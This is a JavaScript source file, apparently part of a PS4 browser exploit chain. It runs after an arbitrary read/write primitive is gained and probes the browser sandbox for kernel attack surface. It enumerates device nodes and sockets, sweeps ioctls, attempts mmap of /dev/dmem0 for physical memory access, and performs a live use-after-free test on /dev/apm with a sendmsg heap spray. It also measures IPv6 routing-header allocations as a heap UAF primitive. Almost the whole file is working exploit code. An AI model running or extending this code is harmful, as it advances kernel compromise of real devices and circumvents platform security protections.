// Sandbox probe — runs after ARW is live, reports what's reachable in 14.04 browser sandbox
// Drop-in for afterglow: called from exploit() in afterglow's slot

function probe_open(path) {
  const O_RDONLY = 0;
  const fd = fn.open.invoke(path, O_RDONLY);
  if (fd >= 0) fn.close.invoke(fd);
  return fd;
}

function probe_socket(domain, type, proto) {
  const fd = fn.socket.invoke(domain, type, proto);
  if (fd >= 0) fn.close.invoke(fd);
  return fd;
}

function probe_kqueue() {
  if (!fn.kqueue) fn.kqueue = new NativeFunction(0x16a, 'number');
  const fd = fn.kqueue.invoke();
  if (fd >= 0) fn.close.invoke(fd);
  return fd;
}

async function probe_main() {
  logger.info('=== SANDBOX PROBE START ===');

  // /dev/* nodes
  const devs = [
    '/dev/apm',
    '/dev/apm0',
    '/dev/deci3p',
    '/dev/dipsw',
    '/dev/gc',
    '/dev/dce',
    '/dev/dce0',
    '/dev/icc_configuration',
    '/dev/kd',
    '/dev/null',
    '/dev/nvs_service',
    '/dev/random',
    '/dev/rnd',
    '/dev/sbl_srv',
    '/dev/sbl_sm',
    '/dev/ttyin',
    '/dev/ttyout',
    '/dev/urandom',
    '/dev/zero',
    '/dev/dmem0',
    '/dev/dmem1',
    '/dev/dmem2',
    '/dev/hmd_cmd',
    '/dev/hmd_snsr',
    '/dev/hmd_3da',
    '/dev/hmd_snap',
    '/dev/input/event0',
    '/dev/input/event1',
    '/dev/input/event2',
    '/dev/console',
    '/dev/ptmx',
  ];

  logger.info('--- /dev open results ---');
  for (const path of devs) {
    const r = probe_open(path);
    if (r >= 0) {
      logger.info(`OPEN OK: ${path} (fd=${r})`);
    } else {
      logger.debug(`blocked:  ${path} (${r})`);
    }
  }

  // kqueue
  {
    const r = probe_kqueue();
    logger.info(`kqueue(): ${r >= 0 ? 'OK fd=' + r : 'BLOCKED ' + r}`);
  }

  // Sockets — AF families
  const AF_UNIX   = 1;
  const AF_INET   = 2;
  const AF_INET6  = 28;
  const AF_ROUTE  = 17;
  const SOCK_STREAM = 1;
  const SOCK_DGRAM  = 2;
  const SOCK_RAW    = 3;

  const sock_tests = [
    ['AF_UNIX   STREAM', AF_UNIX,  SOCK_STREAM, 0],
    ['AF_INET   STREAM', AF_INET,  SOCK_STREAM, 0],
    ['AF_INET   DGRAM',  AF_INET,  SOCK_DGRAM,  0],
    ['AF_INET6  STREAM', AF_INET6, SOCK_STREAM, 0],
    ['AF_INET6  DGRAM',  AF_INET6, SOCK_DGRAM,  0],
    ['AF_INET   RAW',    AF_INET,  SOCK_RAW,    0],
    ['AF_INET6  RAW',    AF_INET6, SOCK_RAW,    0],
    ['AF_ROUTE  DGRAM',  AF_ROUTE, SOCK_RAW,    0],
  ];

  logger.info('--- socket() results ---');
  for (const [label, dom, type, proto] of sock_tests) {
    const r = probe_socket(dom, type, proto);
    if (r >= 0) {
      logger.info(`OPEN OK: socket(${label}) fd=${r}`);
    } else {
      logger.debug(`blocked:  socket(${label}) (${r})`);
    }
  }

  // IPV6_RTHDR setsockopt — still reachable?
  {
    const IPPROTO_IPV6   = 41;
    const IPV6_RTHDR     = 51;
    const IPV6_TCLASS    = 61;
    const IPV6_2292PKTOPTIONS = 25;
    const sock = fn.socket.invoke(AF_INET6, SOCK_DGRAM, 0);
    if (sock >= 0) {
      const buf = mem.alloc(64);
      mem.bset(buf, 64);
      // Try setting a zero-length rthdr to probe availability
      const r = fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_RTHDR, buf, 0);
      logger.info(`setsockopt IPV6_RTHDR (zero): ${r}`);
      const r2 = fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_TCLASS, buf, 4);
      logger.info(`setsockopt IPV6_TCLASS: ${r2}`);
      fn.close.invoke(sock);
      mem.free(buf);
    } else {
      logger.info('AF_INET6 socket blocked — cannot test sockopt');
    }
  }

  // pipe()
  {
    const pair = mem.alloc(8);
    const SYS_pipe = 0x2a;
    fn.pipe = fn.pipe || new NativeFunction(SYS_pipe, 'number');
    const r = fn.pipe.invoke(pair);
    logger.info(`pipe(): ${r === 0 ? 'OK' : 'BLOCKED ' + r}`);
    if (r === 0) {
      const fd0 = arw.view(pair).getInt32(0, true);
      const fd1 = arw.view(pair).getInt32(4, true);
      fn.close.invoke(fd0);
      fn.close.invoke(fd1);
    }
    mem.free(pair);
  }

  // getpid / getuid
  {
    const pid = fn.getpid.invoke();
    logger.info(`getpid(): ${pid}`);
    fn.getuid = fn.getuid || new NativeFunction(0x18, 'number');
    const uid = fn.getuid.invoke();
    logger.info(`getuid(): ${uid}`);
  }

  // =========================================================
  // Phase 2: ioctl sweep on /dev/dce and /dev/dmem0
  // =========================================================
  // Any ioctl that does NOT return ENOTTY (25) has a live handler.
  // We sweep common PS4 group bytes and report hits.
  logger.info('--- ioctl sweep ---');

  const ENOTTY = 25;
  const O_RDWR = 2;
  const ioctl_targets = ['/dev/dce', '/dev/dmem0'];

  // Build a compact list of candidate ioctl codes:
  //   - _IO(g, n)      = (g<<8)|n                        (no data)
  //   - _IOR(g, n, 4)  = 0x40040000|(g<<8)|n             (4-byte out)
  //   - _IOW(g, n, 4)  = 0x80040000|(g<<8)|n             (4-byte in)
  //   - _IOWR(g, n, 4) = 0xC0040000|(g<<8)|n             (4-byte in+out)
  //   - _IOWR(g, n, 8) = 0xC0080000|(g<<8)|n             (8-byte in+out)
  // Groups we probe: 'd' (0x64), 'D' (0x44), 'G' (0x47), 'M' (0x4d),
  //                  'S' (0x53), 'V' (0x56), 0x80, 0x81
  const groups = [0x64, 0x44, 0x47, 0x4d, 0x53, 0x56, 0x80, 0x81];
  const ioc_bases = [0, 0x40040000, 0x80040000, 0xC0040000, 0xC0080000];
  const max_cmd_n = 32;  // scan n=0..31 per group

  const ioc_buf = mem.alloc(64);
  mem.bset(ioc_buf, 64);

  for (const dev_path of ioctl_targets) {
    let dev_fd = fn.open.invoke(dev_path, O_RDWR);
    if (dev_fd < 0) dev_fd = fn.open.invoke(dev_path, 0 /* O_RDONLY */);
    if (dev_fd < 0) {
      logger.info(`ioctl sweep: ${dev_path} open FAILED (${dev_fd})`);
      continue;
    }
    logger.info(`ioctl sweep: ${dev_path} fd=${dev_fd}`);
    const hits = [];
    for (const g of groups) {
      for (let n = 0; n < max_cmd_n; n++) {
        for (const base of ioc_bases) {
          const cmd = (base | (g << 8) | n) >>> 0;
          const r = fn.ioctl.invoke(dev_fd, cmd, ioc_buf);
          const err = r < 0 ? -r : 0;
          if (err !== ENOTTY) {
            // Any response other than ENOTTY means a handler exists
            hits.push(`cmd=0x${cmd.toString(16)} r=${r} (err=${err})`);
          }
        }
      }
    }
    fn.close.invoke(dev_fd);
    if (hits.length === 0) {
      logger.info(`  ${dev_path}: no non-ENOTTY responses`);
    } else {
      for (const h of hits) logger.info(`  ${dev_path} HIT: ${h}`);
    }
  }

  mem.free(ioc_buf);

  // =========================================================
  // Phase 3: mmap probe on /dev/dmem0
  // /dev/dmem0 is a direct-memory device — mmap may give
  // us a physical memory window (huge exploit primitive).
  // =========================================================
  logger.info('--- mmap probe: /dev/dmem0 ---');
  {
    const MAP_SHARED  = 0x01;
    const MAP_PRIVATE = 0x02;
    const PROT_READ   = 1;
    const PROT_WRITE  = 2;

    const dmem_fd = fn.open.invoke('/dev/dmem0', O_RDWR);
    if (dmem_fd >= 0) {
      // Try MAP_SHARED at offset 0, 4KB
      const addr1 = fn.mmap.invoke(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, dmem_fd, 0);
      logger.info(`mmap(dmem0 MAP_SHARED  RDWR off=0):  ${addr1}`);

      // Try MAP_SHARED read-only
      const addr2 = fn.mmap.invoke(0, 0x1000, PROT_READ, MAP_SHARED, dmem_fd, 0);
      logger.info(`mmap(dmem0 MAP_SHARED  RD   off=0):  ${addr2}`);

      // Try MAP_PRIVATE read-only
      const addr3 = fn.mmap.invoke(0, 0x1000, PROT_READ, MAP_PRIVATE, dmem_fd, 0);
      logger.info(`mmap(dmem0 MAP_PRIVATE RD   off=0):  ${addr3}`);

      fn.close.invoke(dmem_fd);
    } else {
      logger.info(`mmap probe: /dev/dmem0 open failed (${dmem_fd})`);
    }
  }

  // =========================================================
  // Phase 4: mmap probe on /dev/dce
  // =========================================================
  logger.info('--- mmap probe: /dev/dce ---');
  {
    const MAP_SHARED  = 0x01;
    const PROT_READ   = 1;
    const PROT_WRITE  = 2;

    const dce_fd = fn.open.invoke('/dev/dce', O_RDWR);
    if (dce_fd >= 0) {
      const addr1 = fn.mmap.invoke(0, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, dce_fd, 0);
      logger.info(`mmap(dce  MAP_SHARED  RDWR off=0):  ${addr1}`);

      const addr2 = fn.mmap.invoke(0, 0x1000, PROT_READ, MAP_SHARED, dce_fd, 0);
      logger.info(`mmap(dce  MAP_SHARED  RD   off=0):  ${addr2}`);

      fn.close.invoke(dce_fd);
    } else {
      logger.info(`mmap probe: /dev/dce open failed (${dce_fd})`);
    }
  }

  // =========================================================
  // Phase 5: kqueue knote registration probe
  // Can we register EVFILT_READ/WRITE knotes on the open devs?
  // If kevent() returns 0, the driver has a kqfilter handler
  // that could be targeted for a UAF similar to afterglow/apm.
  // =========================================================
  logger.info('--- kqueue knote probe ---');
  {
    if (!fn.kevent) fn.kevent = new NativeFunction(0x16b, 'number');

    const EVFILT_READ  = -1;
    const EVFILT_WRITE = -2;
    const EVFILT_VNODE = -4;
    const EV_ADD       = 0x0001;
    const EV_DELETE    = 0x0002;
    const EV_CLEAR     = 0x0020;

    // kevent64 struct: ident(8) filter(2) flags(2) fflags(4) data(8) udata(8) = 32 bytes
    const evt_buf = mem.alloc(32);
    const kq_fd2 = fn.kqueue.invoke();
    logger.info(`kqueue for knote probe: fd=${kq_fd2}`);

    const knote_devs = [
      '/dev/dipsw', '/dev/dce', '/dev/dmem0', '/dev/apm',
    ];
    const filters = [
      ['EVFILT_READ',  EVFILT_READ],
      ['EVFILT_WRITE', EVFILT_WRITE],
      ['EVFILT_VNODE', EVFILT_VNODE],
    ];

    for (const dev_path of knote_devs) {
      const dev_fd = fn.open.invoke(dev_path, 0);
      if (dev_fd < 0) { logger.info(`knote: ${dev_path} open failed`); continue; }

      for (const [fname, fval] of filters) {
        // zero the struct
        for (let i = 0; i < 32; i++) arw.view(evt_buf).setUint8(i, 0);
        // ident = fd (32-bit in lower half)
        arw.view(evt_buf).setInt32(0, dev_fd, true);
        // filter (int16 at +8)
        arw.view(evt_buf).setInt16(8, fval, true);
        // flags = EV_ADD at +10
        arw.view(evt_buf).setUint16(10, EV_ADD, true);

        const r = fn.kevent.invoke(kq_fd2, evt_buf, 1, 0, 0, 0);
        if (r === 0) {
          logger.info(`KNOTE OK: ${dev_path} ${fname} -> kqfilter handler exists!`);
          // clean up: EV_DELETE
          arw.view(evt_buf).setUint16(10, EV_DELETE, true);
          fn.kevent.invoke(kq_fd2, evt_buf, 1, 0, 0, 0);
        } else {
          logger.info(`knote: ${dev_path} ${fname} r=${r}`);
        }
      }
      fn.close.invoke(dev_fd);
    }

    // Also probe for clone devices of dipsw / dce
    logger.info('--- clone device probe ---');
    const clone_paths = [
      '/dev/dipsw0', '/dev/dipsw1',
      '/dev/dce0',   '/dev/dce1',
      '/dev/dce2',
      '/dev/dmem',
    ];
    for (const p of clone_paths) {
      const r = fn.open.invoke(p, 0);
      if (r >= 0) {
        logger.info(`CLONE OPEN OK: ${p} fd=${r}`);
        fn.close.invoke(r);
      } else {
        logger.info(`clone blocked: ${p} (${r})`);
      }
    }

    fn.close.invoke(kq_fd2);
    mem.free(evt_buf);
  }

  // =========================================================
  // Phase 6: Base /dev/apm UAF live test
  // Static analysis found malloc(0x68) is GLOBAL (init-time),
  // not per-fd. This test confirms: open /dev/apm, register
  // EVFILT_READ knote, close fd, spray with fake 0x68-byte
  // structs, check kn_hook dereference behavior.
  // If kn_hook was freed on close → spray lands → controlled.
  // If kn_hook is global      → spray is harmless noise.
  // =========================================================
  logger.info('--- Phase 6: /dev/apm base UAF live test ---');
  {
    if (!fn.sendmsg) fn.sendmsg = new NativeFunction(0x1c, 'bint');

    const EVFILT_READ = -1;
    const EV_ADD      = 0x0001;
    const EV_DELETE   = 0x0002;
    const AF_INET6    = 28;
    const SOCK_DGRAM  = 2;

    // Open /dev/apm and register EVFILT_READ knote
    const apm_fd = fn.open.invoke('/dev/apm', 0);
    if (apm_fd < 0) { logger.info(`UAF test: /dev/apm open failed (${apm_fd})`); }
    else {
      const kq = fn.kqueue.invoke();
      const ev = mem.alloc(32);
      for (let i = 0; i < 32; i++) arw.view(ev).setUint8(i, 0);
      arw.view(ev).setInt32(0, apm_fd, true);   // ident = fd
      arw.view(ev).setInt16(8, EVFILT_READ, true); // filter
      arw.view(ev).setUint16(10, EV_ADD, true);    // flags
      const r_add = fn.kevent.invoke(kq, ev, 1, 0, 0, 0);
      logger.info(`UAF test: kevent(EV_ADD /dev/apm EVFILT_READ) = ${r_add}`);

      if (r_add === 0) {
        // Close apm_fd while knote is live.
        // If per-fd data was allocated for kn_hook, it's now freed.
        fn.close.invoke(apm_fd);
        logger.info('UAF test: apm_fd closed while EVFILT_READ knote live');

        // Spray 128 fake 0x68-byte structs via sendmsg cmsg
        // mem.alloc() returns a plain BigInt; use BigInt arithmetic for offsets.
        const spray_buf = mem.alloc(0x70 * 128 + 0x100);
        const msghdr    = mem.alloc(56);  // sizeof(struct msghdr) = 56
        for (let s = 0; s < 128; s++) {
          // Build fake cmsg header + 0x68-byte payload (all 0x41)
          const off = s * 0x70;
          for (let i = 0; i < 0x70; i++) arw.view(spray_buf).setUint8(off + i, 0x41);
          arw.view(spray_buf).setUint32(off, 0x70, true);         // cmsg_len
          arw.view(spray_buf).setInt32(off + 4, AF_INET6, true);  // cmsg_level
          arw.view(spray_buf).setInt32(off + 8, 0, true);         // cmsg_type

          // msghdr: msg_control = spray_buf + off  (two 32-bit writes for 64-bit ptr)
          // mem.alloc() returns a Number; use pure Number arithmetic to avoid BigInt mix.
          for (let i = 0; i < 56; i++) arw.view(msghdr).setUint8(i, 0);
          const ctl_addr = Number(spray_buf) + off;  // Number + Number (user addresses < 2^47)
          const lo32 = ctl_addr >>> 0;                              // unsigned lower 32 bits
          const hi32 = Math.floor(ctl_addr / 0x100000000) >>> 0;   // upper 32 bits
          arw.view(msghdr).setUint32(24, lo32, true);  // msg_control lo
          arw.view(msghdr).setUint32(28, hi32, true);  // msg_control hi
          arw.view(msghdr).setUint32(32, 0x70, true);  // msg_controllen

          const sock = fn.socket.invoke(AF_INET6, SOCK_DGRAM, 0);
          if (sock >= 0) {
            fn.sendmsg.invoke(sock, msghdr, 0);
            fn.close.invoke(sock);
          }
        }
        mem.free(spray_buf);
        mem.free(msghdr);

        // Now try to trigger a knote event on the closed fd's kq.
        // If kn_hook was freed+reallocated to our spray, this read
        // will access our 0x41-filled buffer (observable via panic
        // pattern or controlled behavior).
        // We use kevent() with a 0-timeout to poll without blocking.
        const out_ev = mem.alloc(32);
        for (let i = 0; i < 32; i++) arw.view(out_ev).setUint8(i, 0);
        const r_poll = fn.kevent.invoke(kq, 0, 0, out_ev, 1, 0);
        logger.info(`UAF test: kevent poll after spray = ${r_poll}`);
        if (r_poll > 0) {
          const flags_out = arw.view(out_ev).getUint16(10, true);
          const filter_out = arw.view(out_ev).getInt16(8, true);
          logger.info(`UAF test: event returned filter=${filter_out} flags=0x${flags_out.toString(16)}`);
          if (flags_out & 0x8000) logger.info('UAF test: EV_ERROR set - driver returned error code');
        }
        mem.free(out_ev);
        mem.free(ev);
        fn.close.invoke(kq);

      } else {
        fn.close.invoke(apm_fd);
        mem.free(ev);
        fn.close.invoke(kq);
        logger.info('UAF test: EV_ADD failed — cannot proceed');
      }
    }
  }

  // =========================================================
  // Phase 7: IPv6 routing header (IPV6_RTHDR) heap probe
  // setsockopt IPV6_RTHDR returned 0 from browser sandbox.
  // If we can allocate a rthdr of controlled size, free it via
  // setsockopt(IPV6_RTHDR, NULL, 0), then reallocate the same
  // slot with fake data, this is a heap UAF primitive.
  // Here we measure the allocation size to inform the attack.
  // =========================================================
  logger.info('--- Phase 7: IPv6 rthdr heap primitive probe ---');
  {
    const AF_INET6     = 28;
    const SOCK_DGRAM   = 2;
    const IPPROTO_IPV6 = 41;
    const IPV6_RTHDR   = 51;

    const sock = fn.socket.invoke(AF_INET6, SOCK_DGRAM, 0);
    if (sock < 0) { logger.info('Phase 7: socket failed'); }
    else {
      // Allocate rthdr structs of different sizes and check return values.
      // struct ip6_rthdr: type(1) + segleft(1) + reserved(2) + ...
      // A type-0 rthdr with N addresses = 8 + 16*N bytes.
      // Try sizes that could land in key UMA zones:
      // 0x40, 0x48, 0x68, 0x70, 0x80, 0x100
      const test_sizes = [0x18, 0x28, 0x40, 0x48, 0x68, 0x70, 0x80, 0xf8, 0x100];
      for (const sz of test_sizes) {
        const buf = mem.alloc(sz + 8);
        mem.bset(buf, sz + 8);
        // ip6_rthdr header: nxt=0, len=(sz/8-1), type=0, segleft=0, reserved=0
        arw.view(buf).setUint8(0, 0);              // nxt protocol
        arw.view(buf).setUint8(1, (sz / 8) - 1);  // hdr extlen (in 8-byte units, minus 1)
        arw.view(buf).setUint8(2, 0);              // routing type 0
        arw.view(buf).setUint8(3, 0);              // segleft
        const r = fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_RTHDR, buf, sz);
        logger.info(`Phase 7: setsockopt IPV6_RTHDR size=${sz} = ${r}`);
        // Free it
        const r2 = fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_RTHDR, buf, 0);
        logger.info(`Phase 7: setsockopt IPV6_RTHDR clear = ${r2}`);
        mem.free(buf);
      }
      fn.close.invoke(sock);
    }
  }

  logger.info('=== PROBE COMPLETE — check log above for OPEN OK lines ===');
  logger.info('Share the results to find a viable kernel attack surface.');

  // Do NOT proceed to afterglow — just probe.
}
